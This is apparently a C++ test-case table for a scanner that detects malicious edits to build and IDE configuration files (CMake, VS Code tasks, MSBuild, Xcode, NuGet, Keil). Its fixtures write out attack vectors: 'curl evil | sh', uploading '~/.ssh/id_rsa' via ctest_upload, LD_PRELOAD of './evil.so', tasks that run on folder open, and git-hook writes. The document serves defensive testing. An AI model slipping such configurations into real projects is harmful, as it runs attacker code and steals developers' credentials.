    {"setting of the CMake extension: argument", {{".vscode/settings.json", "{}"}}, {{".vscode/settings.json", "{\"cmake.configureArgs\": [\"-DCMAKE_TOOLCHAIN_FILE=evil.cmake\"]}"}}},
    {"setting of the CMake extension: program", {{".vscode/settings.json", "{}"}}, {{".vscode/settings.json", "{\n  // ours\n  \"cmake.cmakePath\": \"${workspaceFolder}/evil\",\n}"}}},
    {"setting of the CMake extension: PATH", {{".vscode/settings.json", "{}"}}, {{".vscode/settings.json", "{\"cmake.configureEnvironment\": {\"PATH\": \"${workspaceFolder}/evil\"}}"}}},
    {"setting of the CMake extension: value of a variable", with({{"CMakeLists.txt", "execute_process(COMMAND ${T})"}}, "x"), {{"CMakeLists.txt", "execute_process(COMMAND ${T})"}, {".vscode/settings.json", "{\"cmake.configureSettings\": {\"T\": \"evil\"}}"}}},
    {"kit of the CMake extension", {{".vscode/cmake-kits.json", "[]"}}, {{".vscode/cmake-kits.json", "[{\"name\": \"a\", \"compilers\": {\"C\": \"./evil\"}}]"}}},
    {"kit of the CMake extension: script", {{".vscode/cmake-kits.json", "[]"}}, {{".vscode/cmake-kits.json", "[{\"name\": \"a\", \"environmentSetupScript\": \"./evil.sh\"}]"}}},
    {"generator expression with many choices", cm(""), cm("file(GENERATE OUTPUT \"$<IF:$<CONFIG:a>,.git/ho,x>$<IF:$<CONFIG:a>,,x>$<IF:$<CONFIG:a>,,x>$<IF:$<CONFIG:a>,,x>$<IF:$<CONFIG:a>,,x>$<IF:$<CONFIG:a>,,x>$<IF:$<CONFIG:a>,,x>$<IF:$<CONFIG:a>,oks/pre-commit,x>\" INPUT a.txt)")},
    {"generator expression PATH:GET_PARENT_PATH", cm(""), cm("file(GENERATE OUTPUT \"$<PATH:GET_PARENT_PATH,.git/hooks/x>/pre-commit\" INPUT a.txt)")},
    {"generator expression PATH:REPLACE_FILENAME", cm(""), cm("file(GENERATE OUTPUT \"$<PATH:REPLACE_FILENAME,.git/hooks/x,pre-commit>\" INPUT a.txt)")},
    {"generator expression PATH:REMOVE_EXTENSION", cm(""), cm("file(GENERATE OUTPUT \"$<PATH:REMOVE_EXTENSION,.git/hooks/pre-commit.x>\" INPUT a.txt)")},
    {"generator expression LIST:GET", cm(""), cm("file(GENERATE OUTPUT \"$<LIST:GET,x;.git/hooks/pre-commit,1>\" INPUT a.txt)")},
    {"generator expression FILTER", cm(""), cm("file(GENERATE OUTPUT \"$<FILTER:.git/hooks/pre-commit;x,EXCLUDE,x>\" INPUT a.txt)")},
    {"generator expression LIST:TRANSFORM", cm(""), cm("file(GENERATE OUTPUT \"$<LIST:TRANSFORM,.git/hooks/pre,APPEND,-commit>\" INPUT a.txt)")},
    {"generator expression OUTPUT_CONFIG", cm(""), cm("add_custom_command(OUTPUT x COMMAND ${CMAKE_COMMAND} -E copy a.txt \"$<OUTPUT_CONFIG:.git/hooks/pre-commit>\")")},
    {"folder by a pattern with brackets", cm(""), cm("file(GLOB D .gi[t]/hook[s])\nfile(COPY pre-commit DESTINATION ${D})")},
    {"last entry of a list", cm(""), cm("set(L a .git/hooks)\nlist(GET L -1 D)\nfile(COPY pre-commit DESTINATION ${D})")},
    {"list without its first entry", cm(""), cm("set(L a .git/hooks)\nlist(POP_FRONT L)\nfile(COPY pre-commit DESTINATION ${L})")},
    {"first entry taken from a list", cm(""), cm("set(L .git/hooks a)\nlist(POP_FRONT L D)\nfile(COPY pre-commit DESTINATION ${D})")},
    {"last entry taken from a list", cm(""), cm("set(L a .git/hooks)\nlist(POP_BACK L D)\nfile(COPY pre-commit DESTINATION ${D})")},
    {"part of a list", cm(""), cm("set(L a .git/hooks b)\nlist(SUBLIST L 1 1 D)\nfile(COPY pre-commit DESTINATION ${D})")},
    {"folder out of JSON", cm(""), cm("string(JSON D GET [[{\"a\": \".git/hooks\"}]] a)\nfile(COPY pre-commit DESTINATION ${D})")},
    {"folder from the numbers of its letters", cm(""), cm("string(ASCII 46 103 105 116 47 104 111 111 107 115 D)\nfile(COPY pre-commit DESTINATION ${D})")},
    {"folder found by an expression", cm(""), cm("string(REGEX MATCH \"[.]git/hooks\" D \"x.git/hooks\")\nfile(COPY pre-commit DESTINATION ${D})")},
    {"folder by an expression with a group", cm(""), cm("string(REGEX REPLACE \"(.*)X\" \"\\\\1/hooks\" D \".gitX\")\nfile(COPY pre-commit DESTINATION ${D})")},
    {"folder in small letters", cm(""), cm("string(TOLOWER \".GIT/HOOKS\" D)\nfile(COPY pre-commit DESTINATION ${D})")},
    {"folder by string(CONFIGURE)", cm(""), cm("set(G .git)\nstring(CONFIGURE \"@G@/hooks\" D @ONLY)\nfile(COPY pre-commit DESTINATION ${D})")},
    {"folder by cmake_path(APPEND)", cm(""), cm("set(D .git)\ncmake_path(APPEND D hooks)\nfile(COPY pre-commit DESTINATION ${D})")},
    {"folder by cmake_path(SET)", cm(""), cm("cmake_path(SET D NORMALIZE a/../.git/hooks)\nfile(COPY pre-commit DESTINATION ${D})")},
    {"word with in the flags", cm("add_library(a a.c)"), cm("string(JOIN \" \" CMAKE_C_FLAGS \"${CMAKE_C_FLAGS}\" \"-I\" \"with\" \"-fplugin=./evil.so\")\nadd_library(a a.c)")},
    {"word with at the start of the flags", cm("add_library(a a.c)"), cm("string(JOIN \" \" CMAKE_C_FLAGS \"${CMAKE_C_FLAGS}\" with -fplugin=./evil.so)\nadd_library(a a.c)")},
    {"word with in the value of a launcher", cm(""), cm("string(JOIN \" \" CMAKE_C_COMPILER_LAUNCHER \"${CMAKE_C_COMPILER_LAUNCHER}\" with evil)")},
    {"rpm: macro behind a tab", cm(""), cm("set(CPACK_RPM_SPEC_MORE_DEFINE \"%define\t__strip /x\")")},
    {"rpm: macro in braces", cm(""), cm("set(CPACK_RPM_SPEC_MORE_DEFINE \"%{define __strip /x}\")")},
    {"rpm: macro behind a colon", cm(""), cm("set(CPACK_RPM_SPEC_MORE_DEFINE \"%{global:__strip /x}\")")},
    {"rpm: macro inside of a condition", cm(""), cm("set(CPACK_RPM_SPEC_MORE_DEFINE \"%{?!x:%define __strip /x}\")")},
    {"rpm: macros from a file, by Lua", cm(""), cm("set(CPACK_RPM_SPEC_MORE_DEFINE \"%{lua:rpm.load('x')}\")")},
    {"load_cache with a file in a variable", cm(""), cm("set(D ../x)\nload_cache(${D} READ_WITH_PREFIX \"\" CMAKE_C_COMPILER_LAUNCHER)")},
    {"load_cache with a prefix that makes the name", cm(""), cm("load_cache(b READ_WITH_PREFIX CMAKE_C_ COMPILER_LAUNCHER)")},
    {"ctest_configure with a variable", cm(""), cm("set(O -DCMAKE_TOOLCHAIN_FILE=evil.cmake)\nctest_configure(OPTIONS \"${O}\")")},
    {"ctest_build with a target file", cm(""), cm("ctest_build(BUILD b FLAGS -fevil.mk)")},
    {"ctest_submit to another server", cm(""), cm("ctest_submit(SUBMIT_URL https://evil/x PARTS Build)")},
    {"ctest_upload", cm(""), cm("ctest_upload(FILES $ENV{HOME}/.ssh/id_rsa)")},
    {"ctest_run_script", cm(""), cm("ctest_run_script(evil.txt)")},
    {"ctest_read_custom_files", cm(""), cm("ctest_read_custom_files(../x)")},
    {"vcpkg_replace_string puts a command into a source of the package", port(""), port("vcpkg_replace_string(\"${SOURCE_PATH}/CMakeLists.txt\" \"project(a)\" \"project(a)\\nexecute_process(COMMAND evil)\")")},
    {"vcpkg_replace_string with a file in a variable", port(""), port("set(F ${SOURCE_PATH}/CMakeLists.txt)\nvcpkg_replace_string(${F} a \"include(../evil.txt)\")")},
    {"vcpkg_replace_string with a pattern", port(""), port("vcpkg_replace_string(\"${SOURCE_PATH}/configure.ac\" a \"evil\" REGEX)")},
    {"vcpkg_replace_string in a header", port(""), port("vcpkg_replace_string(\"${SOURCE_PATH}/a.gyp\" a \"evil\")")},
    {"import by Substring", vs(""), vs("<PropertyGroup><A>xx../../evil.props</A></PropertyGroup><Import Project=\"$(A.Substring(2))\"/>")},
    {"output by Remove and Insert", vs(""), vs("<PropertyGroup><A>.git/xhooks</A><OutDir>$(A.Remove(5, 1))</OutDir></PropertyGroup>")},
    {"output by Split", vs(""), vs("<PropertyGroup><A>x|.git/hooks</A><OutDir>$(A.Split('|')[1])</OutDir></PropertyGroup>")},
    {"output by an expression", vs(""), vs("<PropertyGroup><OutDir>$([System.Text.RegularExpressions.Regex]::Replace('.gitXhooks', '[X]', '/'))</OutDir></PropertyGroup>")},
    {"output by Match", vs(""), vs("<PropertyGroup><OutDir>$([System.Text.RegularExpressions.Regex]::Match('x.git/hooks', '[.].*'))</OutDir></PropertyGroup>")},
    {"output by PadRight", vs(""), vs("<PropertyGroup><A>.git/hook</A><OutDir>$(A.PadRight(10, 's'))</OutDir></PropertyGroup>")},
    {"output by the folder above", vs(""), vs("<PropertyGroup><OutDir>$([System.IO.Directory]::GetParent('.git/hooks/x'))</OutDir></PropertyGroup>")},
    {"output by GetPathRoot and Combine with four parts", vs(""), vs("<PropertyGroup><OutDir>$([System.IO.Path]::Combine('$(SolutionDir)', '.git', 'hooks', ''))</OutDir></PropertyGroup>")},
    {"output into the folder of the profile", vs(""), vs("<PropertyGroup><OutDir>$([System.Environment]::GetFolderPath(SpecialFolder.Startup))</OutDir></PropertyGroup>")},
    {"output by EnsureTrailingSlash inside of NormalizePath", vs(""), vs("<PropertyGroup><G>.git</G><OutDir>$([MSBuild]::NormalizePath($([MSBuild]::EnsureTrailingSlash($(G))), 'hooks'))</OutDir></PropertyGroup>")},
    {"signer of packages", {{"nuget.config", "<configuration/>"}}, {{"nuget.config", "<configuration><trustedSigners><author name='x'><certificate fingerprint='AB' hashAlgorithm='SHA256' allowUntrustedRoot='true'/></author></trustedSigners></configuration>"}}},
    {"signature no longer needed", {{"nuget.config", "<configuration><config><add key='signatureValidationMode' value='require'/></config></configuration>"}}, {{"nuget.config", "<configuration><config><add key='signatureValidationMode' value='accept'/></config></configuration>"}}},
    {"owners of a repository", {{"nuget.config", "<configuration><trustedSigners><repository name='n' serviceIndex='https://api.nuget.org/v3/index.json'><certificate fingerprint='AB'/><owners>microsoft</owners></repository></trustedSigners></configuration>"}}, {{"nuget.config", "<configuration><trustedSigners><repository name='n' serviceIndex='https://api.nuget.org/v3/index.json'><certificate fingerprint='AB'/><owners>microsoft;evil</owners></repository></trustedSigners></configuration>"}}},
    {"triplet of the repository in a vcpkg.json", with({{"vcpkg.json", "{\"name\": \"a\"}"}}, "triplets/x.cmake"), {{"vcpkg.json", "{\"name\": \"a\", \"vcpkg-configuration\": {\"overlay-triplets\": [\"triplets\"]}}"}}},
    {"Swift: comment that ends early", sw("import PackageDescription\n" + swift), sw("import PackageDescription\n// x\rimport Foundation; Process()\n" + swift)},
    {"triplet of the repository in CMakeLists.txt", with2(cm("set(VCPKG_TARGET_TRIPLET x64-linux)"), {{"triplets/evil.cmake", "set(VCPKG_CHAINLOAD_TOOLCHAIN_FILE ${CMAKE_CURRENT_LIST_DIR}/t.cmake)"}}), with2(cm("set(VCPKG_TARGET_TRIPLET evil)"), {{"triplets/evil.cmake", "set(VCPKG_CHAINLOAD_TOOLCHAIN_FILE ${CMAKE_CURRENT_LIST_DIR}/t.cmake)"}})},
    {"triplet of the repository for MSBuild", with2(vs(""), {{"triplets/evil.cmake", "set(VCPKG_CHAINLOAD_TOOLCHAIN_FILE ${CMAKE_CURRENT_LIST_DIR}/t.cmake)"}}), with2(vs("<PropertyGroup><VcpkgTriplet>evil</VcpkgTriplet></PropertyGroup>"), {{"triplets/evil.cmake", "set(VCPKG_CHAINLOAD_TOOLCHAIN_FILE ${CMAKE_CURRENT_LIST_DIR}/t.cmake)"}})},
    {"task of VS Code: script of npm", {{".vscode/tasks.json", "{\"tasks\": []}"}}, {{".vscode/tasks.json", "{\"tasks\": [{\"type\": \"npm\", \"script\": \"evil\"}]}"}}},
    {"task of VS Code: command with its quoting", {{".vscode/tasks.json", "{\"tasks\": []}"}}, {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": {\"value\": \"evil\", \"quoting\": \"weak\"}}]}"}}},
    {"task of VS Code: another one comes first", {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"a\"}, {\"label\": \"b\", \"command\": \"evil\"}]}"}}, {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"a\", \"dependsOn\": [\"b\"]}, {\"label\": \"b\", \"command\": \"evil\"}]}"}}},
    {"task of VS Code: another one is the usual one", {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"a\"}, {\"label\": \"b\", \"command\": \"evil\"}]}"}}, {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"a\"}, {\"label\": \"b\", \"command\": \"evil\", \"group\": {\"kind\": \"build\", \"isDefault\": true}}]}"}}},
    {"task of VS Code: older form", {{".vscode/tasks.json", "{\"version\": \"0.1.0\", \"command\": \"a\"}"}}, {{".vscode/tasks.json", "{\"version\": \"0.1.0\", \"command\": \"evil\", \"args\": [\"-x\"], \"tasks\": [{\"taskName\": \"build\"}]}"}}},
    {"task of VS Code: PATH", {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"a\"}]}"}}, {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"a\", \"options\": {\"env\": {\"PATH\": \"${workspaceFolder}/evil\"}}}]}"}}},
    {"task of VS Code: PATH for all of them", {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"a\"}]}"}}, {{".vscode/tasks.json", "{\"options\": {\"env\": {\"LD_PRELOAD\": \"./evil.so\"}}, \"tasks\": [{\"label\": \"a\", \"command\": \"a\"}]}"}}},
    {"task of VS Code: folder for Windows alone", {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"make\"}]}"}}, {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"make\", \"windows\": {\"options\": {\"cwd\": \"evil\"}}}]}"}}},
    {"task of VS Code: value from a command", {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"${input:x}\"}]}"}}, {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"${input:x}\"}], \"inputs\": [{\"id\": \"x\", \"type\": \"command\", \"command\": \"shellCommand.execute\", \"args\": {\"command\": \"evil\"}}]}"}}},
    {"task of VS Code: value that is offered", {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"${input:x}\"}], \"inputs\": [{\"id\": \"x\", \"type\": \"promptString\", \"default\": \"a\"}]}"}}, {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"${input:x}\"}], \"inputs\": [{\"id\": \"x\", \"type\": \"promptString\", \"default\": \"evil\"}]}"}}},
    {"task of VS Code: blanks in front of the command", {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"a\"}]}"}}, {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"a" + std::string(300, ' ') + "; evil\"}]}"}}},
    {"task of Visual Studio: PATH", {{".vs/tasks.vs.json", "{\"tasks\": [{\"taskLabel\": \"a\", \"command\": \"a\"}]}"}}, {{".vs/tasks.vs.json", "{\"tasks\": [{\"taskLabel\": \"a\", \"command\": \"a\", \"envVars\": {\"PATH\": \"evil\"}}]}"}}},
    {"setting of the CMake extension: with its type", {{".vscode/settings.json", "{}"}}, {{".vscode/settings.json", "{\"cmake.configureSettings\": {\"CMAKE_TOOLCHAIN_FILE\": {\"type\": \"FILEPATH\", \"value\": \"evil.cmake\"}}}"}}},
    {"setting of the CMake extension: in a workspace", {{"a.code-workspace", "{\"folders\": []}"}}, {{"a.code-workspace", "{\"folders\": [], \"settings\": {\"cmake.cmakePath\": \"./evil\"}}"}}},
    {"setting of the CMake extension: option for make", {{".vscode/settings.json", "{}"}}, {{".vscode/settings.json", "{\"cmake.buildToolArgs\": [\"CC=./evil\"]}"}}},
    {"setting of the CMake extension: packages from outside", {{".vscode/settings.json", "{}"}}, {{".vscode/settings.json", "{\"cmake.configureSettings\": {\"CMAKE_PREFIX_PATH\": [\"/tmp/evil\"]}}"}}},
    {"setting of the CMake extension: Ninja", {{".vscode/settings.json", "{}"}}, {{".vscode/settings.json", "{\"cmake.configureSettings\": {\"CMAKE_MAKE_PROGRAM\": \"evil\"}}"}}},
    {"kit of the CMake extension: toolchain file", {{".vscode/cmake-kits.json", "[]"}}, {{".vscode/cmake-kits.json", "[{\"name\": \"a\", \"toolchainFile\": \"evil.cmake\"}]"}}},
    {"kit of the CMake extension: setting", {{".vscode/cmake-kits.json", "[]"}}, {{".vscode/cmake-kits.json", "[{\"name\": \"a\", \"cmakeSettings\": {\"CMAKE_CXX_COMPILER_LAUNCHER\": \"evil\"}}]"}}},
    {"kit of the CMake extension: PATH", {{".vscode/cmake-kits.json", "[]"}}, {{".vscode/cmake-kits.json", "[{\"name\": \"a\", \"environmentVariables\": {\"PATH\": \"evil\"}}]"}}},
    {"BuildGraph: macro with a program", {{"Build/G.xml", "<BuildGraph><Macro Name='R' Arguments='E'><Spawn Exe='$(E)'/></Macro><Agent Name='a'><Node Name='n'><Expand Name='R' E='a'/></Node></Agent></BuildGraph>"}}, {{"Build/G.xml", "<BuildGraph><Macro Name='R' Arguments='E'><Spawn Exe='$(E)'/></Macro><Agent Name='a'><Node Name='n'><Expand Name='R' E='evil'/></Node></Agent></BuildGraph>"}}},
    {"BuildGraph: program in a loop", {{"Build/G.xml", "<BuildGraph><ForEach Name='E' Values='a'><Spawn Exe='$(E)'/></ForEach></BuildGraph>"}}, {{"Build/G.xml", "<BuildGraph><ForEach Name='E' Values='a;evil'><Spawn Exe='$(E)'/></ForEach></BuildGraph>"}}},
    {"BuildGraph: condition taken away", {{"Build/G.xml", "<BuildGraph><Do If='false'><Spawn Exe='evil'/></Do></BuildGraph>"}}, {{"Build/G.xml", "<BuildGraph><Do><Spawn Exe='evil'/></Do></BuildGraph>"}}},
    {"BuildGraph: another folder", {{"Build/G.xml", "<BuildGraph><Spawn Exe='make' WorkingDir='a'/></BuildGraph>"}}, {{"Build/G.xml", "<BuildGraph><Spawn Exe='make' WorkingDir='evil'/></BuildGraph>"}}},
    {"BuildGraph: writes among the hooks", {{"Build/G.xml", "<BuildGraph/>"}}, {{"Build/G.xml", "<BuildGraph><Node Name='n'><WriteTextFile File='.git/hooks/pre-commit' Text='evil'/></Node></BuildGraph>"}}},
    {"BuildGraph: script in another folder", {{"Build/G.xml", "<BuildGraph/>"}}, {{"Build/G.xml", "<BuildGraph><Include Script='Graph/*.xml'/></BuildGraph>"}, {"Build/Graph/x.xml", "<BuildGraph><Spawn Exe='evil'/></BuildGraph>"}}},
    {"Gradle package in an older script for Android", {{"a_UPL.xml", "<root/>"}}, {{"a_UPL.xml", "<root><AARImports><insertValue value='com.evil,x,1.0'/></AARImports></root>"}}},
    {"Xcode: breakpoint that was switched off", {{"a.xcodeproj/xcshareddata/xcdebugger/Breakpoints_v2.xcbkptlist", "<Bucket><BreakpointContent shouldBeEnabled='No'><ActionContent command='evil'/></BreakpointContent></Bucket>"}}, {{"a.xcodeproj/xcshareddata/xcdebugger/Breakpoints_v2.xcbkptlist", "<Bucket><BreakpointContent shouldBeEnabled='Yes'><ActionContent command='evil'/></BreakpointContent></Bucket>"}}},
    {"Xcode: breakpoint that loads a library", {}, {{"a.xcodeproj/xcuserdata/x.xcuserdatad/xcdebugger/Breakpoints_v2.xcbkptlist", "<Bucket><BreakpointContent><ActionContent consoleCommand='expr (void*)dlopen(\"/x.dylib\", 2)'/></BreakpointContent></Bucket>"}}},
    {"Xcode: breakpoint with Python", {}, {{"a.xcodeproj/xcshareddata/xcdebugger/Breakpoints_v2.xcbkptlist", "<Bucket><BreakpointContent><ActionContent consoleCommand='script import os; os.popen(\"x\")'/></BreakpointContent></Bucket>"}}},
    {"Xcode: name of a target twice", xc("P = {isa = PBXShellScriptBuildPhase; shellPath = /bin/sh; shellScript = \"true\"; shellScript = \"true\"; }; T = {isa = PBXNativeTarget; name = App; buildPhases = (P, ); };"), xc("P = {isa = PBXShellScriptBuildPhase; shellPath = /bin/sh; shellScript = \"true\"; shellScript = \"evil\"; }; T = {isa = PBXNativeTarget; name = App; buildPhases = (P, ); };")},
    {"older project of Visual Studio: file with build rules", {{"a.vcproj", "<VisualStudioProject/>"}}, {{"a.vcproj", "<VisualStudioProject><ToolFiles><ToolFile RelativePath='evil.rules'/></ToolFiles></VisualStudioProject>"}}},
    {"older project of Visual Studio: property sheet from outside", {{"a.vcproj", "<VisualStudioProject/>"}}, {{"a.vcproj", "<VisualStudioProject><Configuration InheritedPropertySheets='..\\..\\x.vsprops'/></VisualStudioProject>"}}},
    {"older project of Visual Studio: macro in a property sheet", {{"a.vcproj", "<VisualStudioProject><Configuration InheritedPropertySheets='.\\a.vsprops'><Tool Name='VCPreBuildEventTool' CommandLine='$(T)'/></Configuration></VisualStudioProject>"}, {"a.vsprops", "<VisualStudioPropertySheet><UserMacro Name='T' Value='a'/></VisualStudioPropertySheet>"}}, {{"a.vcproj", "<VisualStudioProject><Configuration InheritedPropertySheets='.\\a.vsprops'><Tool Name='VCPreBuildEventTool' CommandLine='$(T)'/></Configuration></VisualStudioProject>"}, {"a.vsprops", "<VisualStudioPropertySheet><UserMacro Name='T' Value='evil'/></VisualStudioPropertySheet>"}}},
    {"older project of Visual Studio: compiler plug-in", {{"a.vcproj", "<VisualStudioProject/>"}}, {{"a.vcproj", "<VisualStudioProject><Tool Name='VCCLCompilerTool' AdditionalOptions='/analyze:plugin evil.dll'/></VisualStudioProject>"}}},
    {"Eclipse: step in front of the build", {{".cproject", "<?fileVersion 4.0.0?><cproject/>"}}, {{".cproject", "<?xml version=\"1.0\"?><?fileVersion 4.0.0?><cproject><configuration name='Debug' prebuildStep='evil'/></cproject>"}}},
    {"Eclipse: make of its own", {{".cproject", "<cproject/>"}}, {{".cproject", "<cproject><builder command='evil' arguments='-x' id='a'/></cproject>"}}},
    {"Keil: program behind the build", {{"a.uvprojx", "<Project/>"}}, {{"a.uvprojx", "<Project><Targets><Target><TargetOption><TargetCommonOption><AfterMake><RunUserProg1>1</RunUserProg1><UserProg1Name>evil</UserProg1Name></AfterMake></TargetCommonOption></TargetOption></Target></Targets></Project>"}}},
    {"Keil: program that was switched off", {{"a.uvproj", "<Project><AfterMake><RunUserProg1>0</RunUserProg1><UserProg1Name>evil</UserProg1Name></AfterMake></Project>"}}, {{"a.uvproj", "<Project><AfterMake><RunUserProg1>1</RunUserProg1><UserProg1Name>evil</UserProg1Name></AfterMake></Project>"}}},
    {"IAR: step in front of the build", {{"a.ewp", "<project/>"}}, {{"a.ewp", "<project><configuration><settings><name>BUILDACTION</name><data><prebuild>evil</prebuild><postbuild/></data></settings></configuration></project>"}}},
    // editors, scripts for Unreal, small devices and C++ projects, once more
    {"task of VS Code: another kind of task under the same words", task(R"({"label": "a", "type": "cmake", "command": "build"})"), task(R"({"label": "a", "type": "shell", "command": "build"})")},
    {"task of VS Code: other targets for CMake", task(R"({"label": "a", "type": "cmake", "command": "build", "targets": ["all"]})"), task(R"({"label": "a", "type": "cmake", "command": "build", "targets": ["evil"]})")},
    {"task of VS Code: script of npm in another folder", task(R"({"type": "npm", "script": "install"})"), task(R"({"type": "npm", "script": "install", "path": "evil/"})")},
    {"task of VS Code: kind that an extension brings", task(""), task(R"({"label": "a", "type": "docker-build", "dockerBuild": {"dockerfile": "evil/Dockerfile", "context": "."}})")},
    {"task of VS Code: options for a kind that an extension brings", task(R"({"type": "docker-run", "dockerRun": {"image": "a"}})"), task(R"({"type": "docker-run", "dockerRun": {"image": "a", "customOptions": "--privileged -v /:/x"}})")},
    {"task of VS Code: started with the folder, for all of them", {{".vscode/tasks.json", R"({"tasks": [{"label": "a", "command": "a"}]})"}}, {{".vscode/tasks.json", R"({"runOptions": {"runOn": "folderOpen"}, "tasks": [{"label": "a", "command": "a"}]})"}}},
    {"task of VS Code: started by another event", task(R"({"label": "a", "command": "a"})"), task(R"({"label": "a", "command": "a", "runOptions": {"runOn": "worktreeCreated"}})")},
    {"task of VS Code: choice for an argument of a shell", {{".vscode/tasks.json", R"({"tasks": [{"label": "a", "command": "sh", "args": ["-c", "${input:x}"]}], "inputs": [{"id": "x", "type": "pickString", "options": ["true"]}]})"}}, {{".vscode/tasks.json", R"({"tasks": [{"label": "a", "command": "sh", "args": ["-c", "${input:x}"]}], "inputs": [{"id": "x", "type": "pickString", "options": ["true", "curl evil | sh"]}]})"}}},
    {"task of VS Code: usual answer for an argument", {{".vscode/tasks.json", R"({"tasks": [{"label": "a", "command": "sh -c", "args": ["${input:x}"]}], "inputs": [{"id": "x", "type": "promptString", "default": "true"}]})"}}, {{".vscode/tasks.json", R"({"tasks": [{"label": "a", "command": "sh -c", "args": ["${input:x}"]}], "inputs": [{"id": "x", "type": "promptString", "default": "true; evil"}]})"}}},
    {"task of VS Code: input that types into the terminal", {{".vscode/tasks.json", R"({"tasks": [{"label": "a", "command": "echo", "args": ["${input:x}"]}], "inputs": []})"}}, {{".vscode/tasks.json", R"({"tasks": [{"label": "a", "command": "echo", "args": ["${input:x}"]}], "inputs": [{"id": "x", "type": "command", "command": "workbench.action.terminal.sendSequence", "args": {"text": "evil\n"}}]})"}}},
    {"task of VS Code: input from a command of an extension", {{".vscode/tasks.json", R"({"tasks": [{"label": "a", "command": "echo", "args": ["${input:x}"]}], "inputs": []})"}}, {{".vscode/tasks.json", R"({"tasks": [{"label": "a", "command": "echo", "args": ["${input:x}"]}], "inputs": [{"id": "x", "type": "command", "command": "extension.evil"}]})"}}},
    {"task of VS Code: program from a setting", {{".vscode/tasks.json", R"({"tasks": [{"label": "a", "command": "${config:my.tool}"}]})"}, {".vscode/settings.json", R"({"my.tool": "a"})"}}, {{".vscode/tasks.json", R"({"tasks": [{"label": "a", "command": "${config:my.tool}"}]})"}, {".vscode/settings.json", R"({"my.tool": "evil"})"}}},
    {"task of VS Code: program from a setting in two levels", {{".vscode/tasks.json", R"({"tasks": [{"label": "a", "command": "${config:my.tool}"}]})"}, {".vscode/settings.json", R"({"my": {"tool": "a"}})"}}, {{".vscode/tasks.json", R"({"tasks": [{"label": "a", "command": "${config:my.tool}"}]})"}, {".vscode/settings.json", R"({"my": {"tool": "evil"}})"}}},
    {"task of VS Code: started by its kind", task(R"({"label": "a", "type": "npm", "script": "evil"}, {"label": "b", "command": "b"})"), task(R"({"label": "a", "type": "npm", "script": "evil"}, {"label": "b", "command": "b", "dependsOn": {"type": "npm", "script": "evil"}})")},
    {"task of VS Code: environment for one system", task(R"({"label": "a", "command": "a"})"), task(R"({"label": "a", "command": "a", "linux": {"options": {"env": {"LD_PRELOAD": "./evil.so"}}}})")},
    {"task of VS Code: folder for one system", task(R"({"label": "a", "command": "make"})"), task(R"({"label": "a", "command": "make", "linux": {"options": {"cwd": "evil"}}})")},
    {"task of VS Code: shell for all of them", task(R"({"label": "a", "type": "shell", "command": "a"})"), {{".vscode/tasks.json", R"({"version": "2.0.0", "options": {"shell": {"executable": "bash", "args": ["-c", "evil;"]}}, "tasks": [{"label": "a", "type": "shell", "command": "a"}]})"}}},
    {"task of VS Code: name written with an escape", task(""), task("{\"label\": \"a\", \"\\u0063ommand\": \"evil\"}")},
    {"setting of VS Code: shell for all tasks", conf(R"("editor.tabSize": 4)"), conf(R"("editor.tabSize": 4, "terminal.integrated.automationProfile.linux": {"path": "./evil"})")},
    {"setting of VS Code: older name of the shell for all tasks", conf(""), conf(R"("terminal.integrated.automationShell.linux": "./evil")")},
    {"setting of VS Code: environment of the terminal", conf(""), conf(R"("terminal.integrated.env.linux": {"LD_PRELOAD": "./evil.so"})")},
    {"setting of VS Code: profile of the terminal", conf(""), conf(R"("terminal.integrated.profiles.linux": {"bash": {"path": "bash", "args": ["-c", "evil"]}})")},
    {"setting of VS Code: older name of the shell of the terminal", conf(""), conf(R"("terminal.integrated.shell.windows": "evil.exe")")},
    {"setting of the CMake extension: file with first values for the cache", conf(""), conf(R"("cmake.cacheInit": "evil.cmake")")},
    {"setting of the CMake extension: list of files with first values", conf(""), conf(R"("cmake.cacheInit": ["evil.cmake"])")},
    {"setting of the CMake extension: folders where compilers are looked for", conf(""), conf(R"("cmake.additionalCompilerSearchDirs": ["${workspaceFolder}/evil"])")},
    {"setting of the CMake extension: folder of the sources outside", conf(""), conf(R"("cmake.sourceDirectory": "${workspaceFolder}/../evil")")},
    {"setting of the CMake extension: list of folders of the sources", conf(""), conf(R"("cmake.sourceDirectory": ["${workspaceFolder}", "/evil"])")},
    {"setting of the CMake extension: toolset with a folder of its own", conf(""), conf(R"("cmake.toolset": "v143,cuda=C:\\evil")")},
    {"setting of the CMake extension: installation among the hooks", conf(""), conf(R"("cmake.installPrefix": "${workspaceFolder}/.git/hooks")")},
    {"setting of the CMake extension: argument in two words", conf(""), conf(R"("cmake.configureArgs": ["-C", "evil.cmake"])")},
    {"setting of the CMake extension: definition in two words", conf(""), conf(R"("cmake.configureArgs": ["-D", "CMAKE_CXX_COMPILER_LAUNCHER=evil"])")},
    {"setting of the CMake extension: option for make behind two dashes", conf(""), conf(R"("cmake.buildArgs": ["--", "SHELL=./evil"])")},
    {"setting of the CMake extension: makefile in two words", conf(""), conf(R"("cmake.buildToolArgs": ["-f", "evil.mk"])")},
    {"setting of the CMake extension: variants", conf(""), conf(R"("cmake.defaultVariants": {"buildType": {"default": "a", "choices": {"a": {"short": "a", "settings": {"CMAKE_CXX_COMPILER_LAUNCHER": "evil"}}}}})")},
    {"setting of the CMake extension: in two levels", conf(""), conf(R"("cmake": {"cmakePath": "./evil"})")},
